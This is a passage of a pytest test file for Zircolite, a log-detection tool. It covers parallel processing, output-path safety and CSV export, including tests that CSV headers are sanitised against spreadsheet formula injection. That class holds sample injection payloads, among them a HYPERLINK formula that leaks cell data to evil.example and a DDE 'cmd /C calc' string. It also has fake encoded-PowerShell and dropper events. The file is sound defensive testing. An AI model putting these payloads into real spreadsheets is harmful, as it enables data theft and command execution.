        ).fetchone() is None

        count2, _ = process_single_file_worker(f2, dummy_ctx, "json", None, dummy_args, **kwargs)
        assert count2 == 2
        assert thread_local.core is first_core
        assert first_core.db_connection.execute(
            "SELECT name FROM sqlite_master WHERE type='table' AND name='logs'"
        ).fetchone() is None
        first_core.close()

    def test_thread_mode_closes_all_worker_cores(
        self, tmp_path, make_processing_context, default_args_config, monkeypatch,
    ):
        from zircolite import processing

        files = []
        for index in range(3):
            path = tmp_path / f"ev{index}.json"
            path.write_text(json.dumps({"EventID": index + 1}) + "\n")
            files.append(path)

        created = []
        real_create = processing.create_worker_core

        def tracked_create(ctx, worker_id):
            core = real_create(ctx, worker_id)
            created.append(core)
            return core

        monkeypatch.setattr(processing, "create_worker_core", tracked_create)
        default_args_config.executor = "thread"
        default_args_config.parallel_workers = 2
        ctx = make_processing_context(
            rulesets=[{"title": "match", "id": "m1", "level": "high", "rule": ["SELECT * FROM logs"]}],
            outfile=str(tmp_path / "out.json"),
        )
        processing.process_parallel_streaming(
            ctx, files, "json", None, default_args_config, recommended_workers=2,
        )

        assert created
        assert all(core.db_connection is None for core in created)


class TestPerfileShutdownFinalization:
    """Interrupted per-file runs must still produce valid (closed) JSON."""

    def test_shutdown_break_closes_json_array(self, tmp_path, memory_tracker, monkeypatch):
        from zircolite.processing import process_perfile_streaming

        config_file = tmp_path / "fieldMappings.json"
        config_file.write_text(json.dumps({
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {}, "transforms_enabled": False, "transforms": {},
        }))
        outfile = tmp_path / "detected.json"
        files = []
        for i in range(3):
            f = tmp_path / f"events_{i}.json"
            f.write_text(json.dumps({"EventID": i, "CommandLine": "powershell.exe x"}) + "\n")
            files.append(f)

        logger = MagicMock()
        ctx = ProcessingContext(
            config=str(config_file), logger=logger, no_output=False,
            events_after=time.strptime("2020-01-01T00:00:00", "%Y-%m-%dT%H:%M:%S"),
            events_before=time.strptime("2030-01-01T00:00:00", "%Y-%m-%dT%H:%M:%S"),
            limit=-1, csv_mode=False, time_field="SystemTime",
            db_location=":memory:", delimiter=";",
            rulesets=[{
                "title": "PS", "id": "1", "description": "", "level": "high", "tags": [],
                "rule": ["SELECT * FROM logs WHERE CommandLine LIKE '%powershell%' ESCAPE '\\'"],
            }],
            outfile=str(outfile), ready_for_templating=False,
            package=False, dbfile=None, keepflat=False, memory_tracker=memory_tracker,
        )
        args = Namespace(logs_encoding=None)

        # First loop iteration runs (loop-entry and post-ingestion checks),
        # the next loop iteration triggers the shutdown break.
        checks = iter([False, False, True, True])
        monkeypatch.setattr(
            "zircolite.processing.is_shutdown_requested", lambda: next(checks, True)
        )

        process_perfile_streaming(ctx, files, "json", None, args)

        with open(outfile) as f:
            results = json.load(f)  # must be a valid, closed JSON array
        assert len(results) == 1


class TestDbInputDirectoryExpansion:
    """-D pointed at a directory used to fail while auto-detection coped."""

    def test_directory_expands_to_the_databases_inside(self, tmp_path, test_logger):
        from zircolite.processing import expand_db_path

        (tmp_path / "a.db").write_bytes(b"")
        (tmp_path / "sub").mkdir()
        (tmp_path / "sub" / "b.sqlite").write_bytes(b"")
        (tmp_path / "notes.txt").write_text("ignore me")

        args = argparse.Namespace(fileext=None, no_recursion=False)
        found = expand_db_path(tmp_path, args, test_logger)

        assert [p.name for p in found] == ["a.db", "b.sqlite"]

    def test_fileext_narrows_the_search(self, tmp_path, test_logger):
        from zircolite.processing import expand_db_path

        (tmp_path / "a.db").write_bytes(b"")
        (tmp_path / "b.sqlite").write_bytes(b"")

        args = argparse.Namespace(fileext="db", no_recursion=False)
        found = expand_db_path(tmp_path, args, test_logger)

        assert [p.name for p in found] == ["a.db"]

    def test_file_pattern_narrows_the_search(self, tmp_path, test_logger):
        """-D pointed at a directory honours --file-pattern.

        The explicit -D route skips discover_files entirely, so the pattern was
        silently dropped -- while the auto-detected SQLite route honoured it,
        because discovery had already run.
        """
        from zircolite.processing import expand_db_path

        (tmp_path / "Security.db").write_bytes(b"")
        (tmp_path / "System.db").write_bytes(b"")

        args = argparse.Namespace(
            fileext=None, no_recursion=False, file_pattern="Sec*.db"
        )
        found = expand_db_path(tmp_path, args, test_logger)

        assert [p.name for p in found] == ["Security.db"]

    def test_a_plain_path_is_passed_through(self, tmp_path, test_logger):
        from zircolite.processing import expand_db_path

        db = tmp_path / "single.db"
        db.write_bytes(b"")

        args = argparse.Namespace(fileext=None, no_recursion=False)
        assert expand_db_path(db, args, test_logger) == [db]

    def test_empty_directory_is_fatal(self, tmp_path):
        """Finding no database is as fatal as being handed a missing one.

        Returning [] left the run exiting 0 while the summary still advertised
        an output file that was never written.
        """
        from unittest.mock import MagicMock

        from zircolite.processing import expand_db_path

        logger = MagicMock()
        args = argparse.Namespace(fileext=None, no_recursion=False)

        with pytest.raises(SystemExit) as exc_info:
            expand_db_path(tmp_path, args, logger)
        assert exc_info.value.code != 0


class TestCsvKeepsFieldsFromEveryFile:
    """A field only later files carry must survive into the CSV.

    The header is written before the rows it describes, but the field set is
    only complete once every input has been read. Taking it from the first
    detection and letting ``extrasaction='ignore'`` swallow the rest lost
    evidence without a word: the detection was still reported, the field was
    simply gone from it.
    """

    RULE: ClassVar[list[dict]] = [
        {
            "title": "encoded powershell",
            "id": "cccccccc-0000-0000-0000-000000000001",
            "level": "high",
            "tags": [],
            "rule": ["SELECT * FROM logs WHERE CommandLine LIKE '%-enc %'"],
        }
    ]

    def _corpus(self, tmp_path):
        """Two files, both detecting; only the second carries ParentImage.

        The narrow file is padded so it sorts first, which is what puts the
        incomplete schema in front of the complete one.
        """
        logs = tmp_path / "logs"
        logs.mkdir(parents=True)

        def event(extra, padding=""):
            return json.dumps(
                {
                    "Event": {
                        "System": {
                            "Channel": "Security",
                            "EventID": 4688,
                            "SystemTime": "2024-01-01T00:00:00Z",
                            "Padding": padding,
                        },
                        "EventData": {"CommandLine": "powershell -enc AAAA", **extra},
                    }
                }
            )

        (logs / "narrow.json").write_text(event({}, "x" * 500), encoding="utf-8")
        (logs / "wide.json").write_text(
            event({"ParentImage": "C:\\evil\\dropper.exe"}), encoding="utf-8"
        )
        ruleset = tmp_path / "rules.json"
        ruleset.write_text(json.dumps(self.RULE), encoding="utf-8")
        return logs, ruleset

    def _run(self, tmp_path, *mode_flags):
        logs, ruleset = self._corpus(tmp_path)
        out = tmp_path / "out.csv"
        argv = [
            "zircolite.py",
            "--evtx", str(logs),
            "-j",
            "--ruleset", str(ruleset),
            "--csv",
            "--no-auto-mode",
            "-o", str(out),
            "-l", str(tmp_path / "zircolite.log"),
            "--quiet",
            *mode_flags,
        ]
        with patch.object(sys, "argv", argv):
            zircolite.cli.main()
        rows = list(csv.DictReader(out.read_text(encoding="utf-8").splitlines(), delimiter=";"))
        return rows

    @pytest.mark.parametrize(
        "mode_flags",
        [pytest.param(("--no-parallel",), id="per-file"),
         pytest.param((), id="parallel"),
         pytest.param(("--unified-db",), id="unified")],
    )
    def test_the_later_file_s_field_reaches_the_csv(self, tmp_path, mode_flags):
        rows = self._run(tmp_path, *mode_flags)

        assert len(rows) == 2
        assert "ParentImage" in rows[0]
        assert {r.get("ParentImage") for r in rows} == {"", "C:\\evil\\dropper.exe"}

    @pytest.mark.parametrize(
        "mode_flags",
        [pytest.param(("--no-parallel",), id="per-file"),
         pytest.param((), id="parallel"),
         pytest.param(("--unified-db",), id="unified")],
    )
    def test_the_database_row_id_is_not_a_detection_field(self, tmp_path, mode_flags):
        """``SELECT *`` returns it; it identifies a row in a discarded database.

        The streaming header always dropped it, so leaving it in the buffered
        one gave the same corpus a different column set per mode.
        """
        rows = self._run(tmp_path, *mode_flags)

        assert "row_id" not in rows[0]

    def test_every_mode_produces_the_same_columns(self, tmp_path):
        columns = [
            set(self._run(tmp_path / mode, *flags)[0])
            for mode, flags in (
                ("perfile", ("--no-parallel",)),
                ("parallel", ()),
                ("unified", ("--unified-db",)),
            )
        ]

        assert columns[0] == columns[1] == columns[2]


class TestPerfileDbPaths:
    """Each input gets its own export name, and no two names can collide."""

    def test_generated_suffixes_do_not_collide(self, tmp_path):
        paths = perfile_db_paths(str(tmp_path / "out.db"), [
            tmp_path / "a/4_log.json", tmp_path / "b/5_log.json",
            tmp_path / "c/log.json", tmp_path / "d/log.json",
        ])
        assert len(set(paths)) == 4
        for path in paths:
            with path.open("x") as output:
                output.write("database")

    def test_names_differing_only_in_case_do_not_collide(self, tmp_path):
        paths = perfile_db_paths(str(tmp_path / "x.db"), [tmp_path / "a/Log.json", tmp_path / "b/log.json"])
        assert [path.name for path in paths] == ["x_Log.json.db", "x_2_log.json.db"]


# ---------------------------------------------------------------------------
# Output paths that alias an input
# ---------------------------------------------------------------------------


ROOT = Path(__file__).resolve().parents[1]


@pytest.mark.parametrize("mode", ["perfile", "unified", "thread", "process", "database"])
@pytest.mark.parametrize("alias", ["direct", "symlink", "hardlink"])
def test_cli_rejects_output_aliasing_an_input(tmp_path, field_mappings_file, mode, alias):
    inputs = tmp_path / "inputs"
    inputs.mkdir()
    source = inputs / ("a.db" if mode == "database" else "a.jsonl")
    if mode == "database":
        with closing(sqlite3.connect(source)) as db:
            db.execute("CREATE TABLE logs(Value TEXT)")
            db.execute("INSERT INTO logs VALUES ('a')")
            db.commit()
    else:
        source.write_text('{"Value":"a"}\n')
        (inputs / "b.jsonl").write_text('{"Value":"b"}\n')
    original = source.read_bytes()
    output = source
    if alias != "direct":
        output = tmp_path / "alias.json"
        if alias == "symlink":
            output.symlink_to(source)
        else:
            os.link(source, output)
    rules = tmp_path / "rules.json"
    rules.write_text(json.dumps([{"title": "all", "rule": ["SELECT * FROM logs"]}]))
    options = ["--db-input"] if mode == "database" else ["--jsononly", "--no-auto-mode"]
    if mode == "unified":
        options.append("--unified-db")
    elif mode == "perfile":
        options.append("--no-parallel")
    elif mode in ("thread", "process"):
        options += ["--parallel-workers", "2", "--executor", mode]
    result = subprocess.run([
        sys.executable, str(ROOT / "zircolite.py"), "-e", str(inputs),
        "-r", str(rules), "-c", field_mappings_file, "-o", str(output),
        "-l", str(tmp_path / "run.log"), "--quiet", *options,
    ], cwd=tmp_path, capture_output=True, text=True, timeout=120)
    assert result.returncode == 2, result.stdout + result.stderr
    assert source.read_bytes() == original
    assert "output" in (result.stdout + result.stderr).lower()


@pytest.mark.parametrize("mode", ["perfile", "unified", "parallel", "database"])
def test_library_rejects_output_aliasing_an_input(tmp_path, make_processing_context, mode):
    source = tmp_path / "events.jsonl"
    if mode == "database":
        with closing(sqlite3.connect(source)) as db:
            db.execute("CREATE TABLE logs(Value TEXT)")
            db.execute("INSERT INTO logs VALUES ('a')")
            db.commit()
    else:
        source.write_text('{"Value":"a"}\n')
    original = source.read_bytes()
    ctx = make_processing_context(no_output=False, outfile=str(source))
    args = Namespace(json_input=True)
    with pytest.raises(ValueError, match="output"):
        if mode == "database":
            process_db_input(ctx, args, file_list=[source])
        else:
            process = {"perfile": process_perfile_streaming, "unified": process_unified_streaming,
                       "parallel": process_parallel_streaming}[mode]
            process(ctx, [source], "json", None, args)
    assert source.read_bytes() == original


@pytest.mark.parametrize("no_output", [False, True])
def test_separate_output_or_disabled_output_preserves_input(tmp_path, make_processing_context, no_output):
    source = tmp_path / "events.jsonl"
    source.write_text('{"Value":"a"}\n')
    original = source.read_bytes()
    output = source if no_output else tmp_path / "results.json"
    if not no_output:
        output.write_text("old report")
    ctx = make_processing_context(no_output=no_output, outfile=str(output), rulesets=[
        {"title": "all", "rule": ["SELECT * FROM logs"]},
    ])
    core, results = process_unified_streaming(ctx, [source], "json", None, Namespace(json_input=True))
    core.close()
    assert results[0]["count"] == 1
    assert source.read_bytes() == original
    if not no_output:
        assert json.loads(output.read_text())[0]["matches"][0]["Value"] == "a"


# ---------------------------------------------------------------------------
# Unusable saved databases
# ---------------------------------------------------------------------------


def write_json(path, value):
    path.write_text(json.dumps(value))
    return path


def run_cli(tmp_path, source, rules, *options):
    output = tmp_path / 'results.json'
    completed = subprocess.run(
        [sys.executable, str(ROOT / 'zircolite.py'), '-e', str(source),
         '-r', str(rules), '-o', str(output), '-l', str(tmp_path / 'run.log'),
         '--quiet', *map(str, options)],
        cwd=tmp_path, capture_output=True, text=True, timeout=120,
    )
    assert completed.returncode == 0, completed.stdout + completed.stderr
    return json.loads(output.read_text())


@pytest.mark.parametrize('bad_kind', ['corrupt', 'missing_logs'])
def test_skipped_database_is_reported_as_failed(tmp_path, bad_kind):
    inputs = tmp_path / 'inputs'
    inputs.mkdir()
    rules = write_json(tmp_path / 'rules.json', [
        {'title': 'all', 'rule': ['SELECT * FROM logs']},
    ])
    with sqlite3.connect(inputs / 'good.db') as db:
        db.execute('CREATE TABLE logs(row_id INTEGER PRIMARY KEY, Value TEXT)')
        db.execute("INSERT INTO logs(Value) VALUES ('event')")
    bad = inputs / 'bad.db'
    if bad_kind == 'corrupt':
        bad.write_bytes(b'not a database; preserve me')
    else:
        with sqlite3.connect(bad) as db:
            db.execute('CREATE TABLE other_table(Value TEXT)')
    original = bad.read_bytes()
    report = tmp_path / 'performance.json'
    results = run_cli(tmp_path, inputs, rules, '-D', '--performance-json', report)
    assert results[0]['count'] == 1
    performance = json.loads(report.read_text())
    assert performance['status'] == 'partial'
    assert next(record for record in performance['files'] if record['sources'] == [str(bad)])['status'] == 'failed'
    assert bad.read_bytes() == original


def _saved_db(path, page_size, *, logs=True):
    db = sqlite3.connect(path)
    db.execute(f'PRAGMA page_size = {page_size}')
    if logs:
        db.execute('CREATE TABLE logs(row_id INTEGER PRIMARY KEY, Value TEXT)')
        db.execute('INSERT INTO logs(Value) VALUES (?)', (path.name,))
    else:
        db.execute('CREATE TABLE other_table(Value TEXT)')
    db.commit()
    db.close()
    return path


class TestDbInputPageSizes:
    """A saved database is analysed whatever page size it was written with."""

    def _run(self, tmp_path, working_db):
        rules = write_json(tmp_path / 'rules.json', [{'title': 'all', 'rule': ['SELECT * FROM logs']}])
        report = tmp_path / 'performance.json'
        options = ['-D', '--performance-json', report]
        if working_db == 'disk':
            work = tmp_path / 'work'
            work.mkdir()
            options += ['--working-db', 'disk', '--working-db-dir', work]
        results = run_cli(tmp_path, tmp_path / 'inputs', rules, *options)
        return results, json.loads(report.read_text())

    @pytest.mark.parametrize('working_db', ['memory', 'disk'])
    @pytest.mark.parametrize('sizes', [(4096, 65536), (65536, 4096)])
    def test_both_databases_are_analysed(self, tmp_path, working_db, sizes):
        inputs = tmp_path / 'inputs'
        inputs.mkdir()
        for name, size in zip(('a.db', 'b.db'), sizes, strict=True):
            _saved_db(inputs / name, size)
        results, performance = self._run(tmp_path, working_db)
        assert sum(result['count'] for result in results) == 2
        assert performance['status'] == 'complete'

    def test_a_4k_database_alone_on_disk(self, tmp_path):
        inputs = tmp_path / 'inputs'
        inputs.mkdir()
        _saved_db(inputs / 'a.db', 4096)
        results, performance = self._run(tmp_path, 'disk')
        assert sum(result['count'] for result in results) == 1
        assert performance['status'] == 'complete'

    @pytest.mark.parametrize('working_db', ['memory', 'disk'])
    @pytest.mark.parametrize('first', ['empty_file', 'no_logs_table'])
    def test_an_unusable_database_does_not_spoil_the_next(self, tmp_path, working_db, first):
        inputs = tmp_path / 'inputs'
        inputs.mkdir()
        if first == 'empty_file':
            (inputs / 'a.db').write_bytes(b'')
        else:
            _saved_db(inputs / 'a.db', 4096, logs=False)
        _saved_db(inputs / 'b.db', 65536)
        results, performance = self._run(tmp_path, working_db)
        assert sum(result['count'] for result in results) == 1
        assert performance['status'] == 'partial'


class TestCsvHeaderIsSanitised:
    """Column names reach the CSV header row, so they get the value guard too.

    A ``-D`` database brings its own schema, so a column can be called
    ``=HYPERLINK(...)``. Values are prefixed with ``'`` against formula
    injection, and so is every header cell: a raw name would be a live formula
    in the spreadsheet.
    """

    RULE: ClassVar[list[dict]] = TestCsvKeepsFieldsFromEveryFile.RULE
    NAMES: ClassVar[tuple[str, ...]] = (
        '=HYPERLINK("http://evil.example/?"&A2)',
        '+HYPERLINK("http://evil.example/?"&A2)',
        "-2+3+cmd|' /C calc'!A0",
        "@SUM(1)",
    )
    FORMULA_PREFIXES: ClassVar[tuple[str, ...]] = ("=", "+", "-", "@", "\t", "\r")

    def _header(self, tmp_path, *argv_tail):
        ruleset = tmp_path / "rules.json"
        ruleset.write_text(json.dumps(self.RULE), encoding="utf-8")
        out = tmp_path / "out.csv"
        argv = ["zircolite.py", "--ruleset", str(ruleset), "--csv", "-o", str(out),
                "-l", str(tmp_path / "zircolite.log"), "--quiet", *argv_tail]
        with patch.object(sys, "argv", argv):
            zircolite.cli.main()
        rows = list(csv.reader(out.read_text(encoding="utf-8").splitlines(), delimiter=";"))
        assert len(rows) >= 2
        return rows[0]

    def test_database_column_names_are_not_formulas(self, tmp_path):
        db = tmp_path / "evil.db"
        quoted = ['"' + name.replace('"', '""') + '"' for name in self.NAMES]
        with closing(sqlite3.connect(db)) as conn:
            conn.execute(f"CREATE TABLE logs (CommandLine TEXT, {', '.join(q + ' TEXT' for q in quoted)})")
            conn.execute(
                f"INSERT INTO logs (CommandLine, {', '.join(quoted)}) VALUES ({', '.join('?' * (len(quoted) + 1))})",
                ["powershell -enc AAAA", *("x" for _ in quoted)],
            )
            conn.commit()

        header = self._header(tmp_path, "--db-input", "-e", str(db))

        assert [h for h in header if h.startswith(self.FORMULA_PREFIXES)] == []
        for name in self.NAMES:
            assert "'" + name in header

    @pytest.mark.parametrize(
        "mode_flags",
        [pytest.param(("--no-parallel",), id="per-file"),
         pytest.param((), id="parallel"),
         pytest.param(("--unified-db",), id="unified")],
    )
    def test_split_derived_column_names_are_not_formulas(self, tmp_path, mode_flags):
        logs = tmp_path / "logs"
        logs.mkdir(parents=True)
        hashes = ",".join(["MD5=abc", *(f"{name}=x" for name in self.NAMES)])
        for name in ("a.json", "b.json"):
            (logs / name).write_text(json.dumps({"Event": {
                "System": {"EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational",
                           "SystemTime": "2024-01-01T00:00:00Z"},
                "EventData": {"CommandLine": "powershell -enc AAAA", "Hashes": hashes},
            }}), encoding="utf-8")

        header = self._header(tmp_path, "--evtx", str(logs), "-j", "--no-auto-mode", *mode_flags)

        assert "MD5" in header
        assert [h for h in header if h.startswith((*self.FORMULA_PREFIXES, "'"))] == []

    def test_buffered_writer_sanitises_header_but_keeps_rows_aligned(self, dummy_ctx, tmp_path):
        """The retained-results path: the cell under the renamed header keeps its value."""
        dummy_ctx.no_output = False
        dummy_ctx.csv_mode = True
        dummy_ctx.outfile = str(tmp_path / "results.csv")
        formula = '=HYPERLINK("http://evil.example")'

        _write_csv_results(dummy_ctx, [
            {"title": "Rule A", "rule_level": "high", "count": 1,
             "matches": [{formula: "value", "User": "alice"}]},
        ])

        with open(dummy_ctx.outfile, encoding="utf-8", newline="") as fh:
            header, row = list(csv.reader(fh, delimiter=dummy_ctx.delimiter))
        assert formula not in header
        assert row[header.index("'" + formula)] == "value"
        assert row[header.index("User")] == "alice"


def test_csv_spool_sanitizes_cells_once(tmp_path, monkeypatch):
    from types import SimpleNamespace

    from zircolite import utils
    from zircolite.performance import FileMetrics
    from zircolite.processing import _CsvResultSpool

    original = utils.sanitize_value_for_csv
    visited = []

    def sanitize(value):
        visited.append(value)
        return original(value)

    monkeypatch.setattr(utils, "sanitize_value_for_csv", sanitize)
    output = tmp_path / "once.csv"
    ctx = SimpleNamespace(outfile=str(output), delimiter=";", parent_metrics=FileMetrics())
    spool = _CsvResultSpool(ctx)
    spool.add({"title": "=title", "description": "a\nb", "rule_level": "high", "count": 1,
               "matches": [{"CommandLine": "once", "Other": "+formula", "Nested": {"x": 1}}]})
    spool.finish()
    with output.open(newline="") as handle:
        assert list(csv.DictReader(handle, delimiter=";")) == [{
            "rule_title": "'=title", "rule_description": "a b", "rule_level": "high", "rule_count": "1",
            "CommandLine": "once", "Other": "'+formula", "Nested": '{"x":1}',
        }]
    assert visited.count("once") == 1


@pytest.mark.parametrize("version", [2, 3])
def test_process_workers_keep_result_and_execution_data_without_copying_catalog(version):
    from zircolite.core import ZircoliteCore
    from zircolite.processing import _worker_rules

    rule = {"rule": ["SELECT * FROM logs"], "id": "abc", "title": "test", "level": "high",
            "tags": ["attack.a"], "description": "sample", "filename": "rule.yml",
            "author": "sample", "falsepositives": ["noisy"], "logsource": {"category": "event"},
            "required_fields": ["Field"], "schema_version": version, "fulltext": {"field": "Field"}}
    original = json.dumps(rule)
    other = json.loads(original)
    special = [dict(rule, correlation_plan={}), dict(rule, schema_version=99), {}, {"channel": ["A"]}]
    first, second, *rest = _worker_rules([rule, other, *special])
    assert json.dumps(rule) == original == json.dumps(other)
    assert rest == special
    assert not {"author", "falsepositives", "logsource"}.intersection(first)
    for key in ("required_fields", "schema_version", "fulltext"):
        assert first[key] == rule[key]
    assert ZircoliteCore._rule_result(None, first) == ZircoliteCore._rule_result(None, rule)
    assert first["tags"] is not second["tags"]
    assert first["tags"][0] is second["tags"][0]
    assert first["required_fields"][0] is second["required_fields"][0]


class TestTask2AProcessing:
    def test_check_output_paths_empty_resolved_and_inode(self, tmp_path):
        from zircolite.processing import OutputPathConflict, check_output_paths

        source = tmp_path / "events.json"
        source.write_text("{}")
        hardlink = tmp_path / "hardlink.json"
        os.link(source, hardlink)
        other = tmp_path / "other.json"

        # Empty outputs fast path
        check_output_paths([], [source], "Output")
        check_output_paths([str(other)], [source], "Output")

        with pytest.raises(OutputPathConflict):
            check_output_paths([str(source)], [source], "Output")

        with pytest.raises(OutputPathConflict):
            check_output_paths([str(hardlink)], [source], "Output")

    def test_write_csv_results_sanitizes_title_and_level(self, tmp_path, dummy_ctx):
        from zircolite.processing import _write_csv_results

        dummy_ctx.no_output = False
        dummy_ctx.csv_mode = True
        dummy_ctx.outfile = str(tmp_path / "sanitized.csv")
        _write_csv_results(dummy_ctx, [
            {"title": "=BAD()", "description": "line1\nline2", "rule_level": "+high", "count": 1,
             "matches": [{"User": "alice"}]},
        ])
        with open(dummy_ctx.outfile, encoding="utf-8", newline="") as fh:
            rows = list(csv.DictReader(fh, delimiter=dummy_ctx.delimiter))
        assert rows == [{
            "rule_title": "'=BAD()",
            "rule_description": "line1 line2",
            "rule_level": "'+high",
            "rule_count": "1",
            "User": "alice",
        }]

    def test_csv_result_spool_adopt_file_reads_and_unlinks(self, tmp_path):
        from types import SimpleNamespace

        from zircolite._json import dumps
        from zircolite.performance import FileMetrics
        from zircolite.processing import _CsvResultSpool

        worker_spool = tmp_path / "worker.jsonl"
        worker_spool.write_bytes(
            dumps({"rule_title": "R1", "rule_description": "", "rule_level": "low",
                   "rule_count": "1", "User": "bob"}) + b"\n"
        )
        out = tmp_path / "final.csv"
        ctx = SimpleNamespace(outfile=str(out), delimiter=";", parent_metrics=FileMetrics())
        spool = _CsvResultSpool(ctx)
        spool.columns.add("User")
        spool.adopt_file(str(worker_spool), 1)
        spool.finish()
        assert not worker_spool.exists()
        with out.open(encoding="utf-8", newline="") as fh:
            assert list(csv.DictReader(fh, delimiter=";")) == [{
                "rule_title": "R1", "rule_description": "", "rule_level": "low",
                "rule_count": "1", "User": "bob",
            }]

    def test_compact_ipc_tuples_and_hydration(
        self, tmp_path, make_processing_context, default_args_config, sample_ruleset
    ):
        import threading

        from zircolite.processing import (
            _hydrate_summary,
            _rule_metadata,
            process_single_file_worker,
        )

        event_file = tmp_path / "events.json"
        event_file.write_text(json.dumps(
            {"Event": {"System": {"EventID": 1}, "EventData": {"CommandLine": "powershell.exe"}}}
        ))
        spool_dir = tmp_path / "spool"
        spool_dir.mkdir()
        ctx = make_processing_context(
            rulesets=sample_ruleset,
            outfile=str(tmp_path / "out.json"),
            no_output=False,
            retain_results=False,
        )
        local = threading.local()
        try:
            _, data = process_single_file_worker(
                event_file,
                ctx,
                "json",
                None,
                default_args_config,
                counter_lock=threading.Lock(),
                worker_counter=[0],
                total_filtered_count=[0, 0],
                thread_local=local,
                spool_dir=str(spool_dir),
            )
            assert data["results"]
            assert all(isinstance(entry, tuple) and len(entry) == 2 for entry in data["results"])
            meta = _rule_metadata(sample_ruleset)
            hydrated = [_hydrate_summary(meta, pos, info) for pos, info in data["results"]]
            assert hydrated[0]["title"] == sample_ruleset[0]["title"]
            assert hydrated[0]["sigma"] == sample_ruleset[0]["rule"]
            assert hydrated[0]["count"] == 1
        finally:
            if hasattr(local, "core"):
                local.core.close()

    def test_resolve_file_transforms_does_not_mutate_caller_config(self, tmp_path, test_logger, default_args_config):
        from zircolite.config import ProcessingConfig
        from zircolite.streaming import StreamingEventProcessor

        transform_file = tmp_path / "t.py"
        transform_file.write_text("def transform(param):\n    return param\n")
        config_file = tmp_path / "config.yaml"
        config_file.write_text("exclusions: []\nuseless: [null]\nmappings: {}\nalias: {}\nsplit: {}\ntransforms: {}\ntransforms_enabled: false\n")
        raw_transform = {"type": "python_file", "file": str(transform_file), "alias": False}
        raw_config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms": {"Field": [raw_transform]},
            "transforms_enabled": True,
        }
        proc = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=default_args_config,
            processing_config=ProcessingConfig(disable_progress=True),
            logger=test_logger,
            _raw_config=raw_config,
        )
        assert "code" not in raw_transform
        assert "code" in proc.transforms["Field"][0]

    def test_analysis_snapshot_round_trip(self, tmp_path, test_logger, sample_ruleset, monkeypatch):
        from zircolite import prefilter, sqlscan
        from zircolite.processing import _load_analysis_snapshot, _write_analysis_snapshot

        monkeypatch.delenv("ZIRCOLITE_ANALYSIS_CACHE", raising=False)
        spool_dir = tmp_path / "spool"
        spool_dir.mkdir()
        _write_analysis_snapshot(str(spool_dir), sample_ruleset, test_logger)
        saved_norm = dict(sqlscan._NORMALIZED)
        saved_scans = dict(sqlscan._SCANS)
        saved_plans = dict(prefilter._PLANS)
        saved_pending = dict(prefilter._PENDING_PLANS)
        try:
            sqlscan._NORMALIZED.clear()
            sqlscan._SCANS.clear()
            prefilter._PLANS.clear()
            prefilter._PENDING_PLANS.clear()
            assert _load_analysis_snapshot(str(spool_dir)) is True
            query = sample_ruleset[0]["rule"][0]
            assert query in sqlscan._NORMALIZED
            assert query in sqlscan._SCANS
        finally:
            sqlscan._NORMALIZED.clear()
            sqlscan._NORMALIZED.update(saved_norm)
            sqlscan._SCANS.clear()
            sqlscan._SCANS.update(saved_scans)
            prefilter._PLANS.clear()
            prefilter._PLANS.update(saved_plans)
            prefilter._PENDING_PLANS.clear()
            prefilter._PENDING_PLANS.update(saved_pending)

    def test_analysis_snapshot_handles_missing_normalized_scan_and_pending_plan_sql(
        self, tmp_path, test_logger, monkeypatch
    ):
        from zircolite import prefilter, sqlscan
        from zircolite._json import dumps
        from zircolite.processing import (
            _ANALYSIS_SNAPSHOT,
            _load_analysis_snapshot,
            _write_analysis_snapshot,
        )

        monkeypatch.delenv("ZIRCOLITE_ANALYSIS_CACHE", raising=False)
        query = "SELECT * FROM logs WHERE EventID = 4688 AND CommandLine LIKE '%foo%'"
        norm = "SELECT * FROM logs WHERE EventID = 4688 AND CommandLine LIKE '%foo%'"
        plan_sql = "SELECT * FROM logs WHERE CommandLine LIKE '%foo%'"
        ruleset = [{"title": "Pending", "rule": [query]}]
        saved_norm = dict(sqlscan._NORMALIZED)
        saved_scans = dict(sqlscan._SCANS)
        saved_plans = dict(prefilter._PLANS)
        saved_pending = dict(prefilter._PENDING_PLANS)
        try:
            sqlscan._NORMALIZED.clear()
            sqlscan._SCANS.clear()
            prefilter._PLANS.clear()
            prefilter._PENDING_PLANS.clear()

            # Case 1: query normalized and scanned, but normalized text's scan is missing.
            alt_query = "SELECT * FROM logs WHERE EventID = 4688 AND CommandLine LIKE '%bar%'"
            alt_norm = "SELECT * FROM logs WHERE EventID = 4688 AND CommandLine LIKE '%bar%' COLLATE NOCASE"
            alt_ruleset = [{"title": "MissingNormScan", "rule": [alt_query]}]
            sqlscan._NORMALIZED[alt_query] = alt_norm
            sqlscan.scan_query(alt_query)
            sqlscan._SCANS.pop(alt_norm, None)
            spool_one = tmp_path / "spool_one"
            spool_one.mkdir()
            _write_analysis_snapshot(str(spool_one), alt_ruleset, test_logger)
            assert (spool_one / _ANALYSIS_SNAPSHOT).is_file()
            assert alt_norm in sqlscan._SCANS

            # Case 2: entry exists only in _PENDING_PLANS with a distinct plan.sql.
            sqlscan._NORMALIZED.clear()
            sqlscan._SCANS.clear()
            prefilter._PLANS.clear()
            prefilter._PENDING_PLANS.clear()
            sqlscan._NORMALIZED[query] = norm
            sqlscan.scan_query(query)
            sqlscan.scan_query(norm)
            plan_raw = dumps([plan_sql, plan_sql.index("WHERE") + 6, ["literal", ["foo"]], 3])
            prefilter._PENDING_PLANS[norm] = plan_raw
            spool_two = tmp_path / "spool_two"
            spool_two.mkdir()
            _write_analysis_snapshot(str(spool_two), ruleset, test_logger)
            assert (spool_two / _ANALYSIS_SNAPSHOT).is_file()

            sqlscan._NORMALIZED.clear()
            sqlscan._SCANS.clear()
            prefilter._PLANS.clear()
            prefilter._PENDING_PLANS.clear()
            assert _load_analysis_snapshot(str(spool_two)) is True
            assert plan_sql in sqlscan._SCANS
            assert prefilter._PENDING_PLANS[norm] == plan_raw
        finally:
            sqlscan._NORMALIZED.clear()
            sqlscan._NORMALIZED.update(saved_norm)
            sqlscan._SCANS.clear()
            sqlscan._SCANS.update(saved_scans)
            prefilter._PLANS.clear()
            prefilter._PLANS.update(saved_plans)
            prefilter._PENDING_PLANS.clear()
            prefilter._PENDING_PLANS.update(saved_pending)
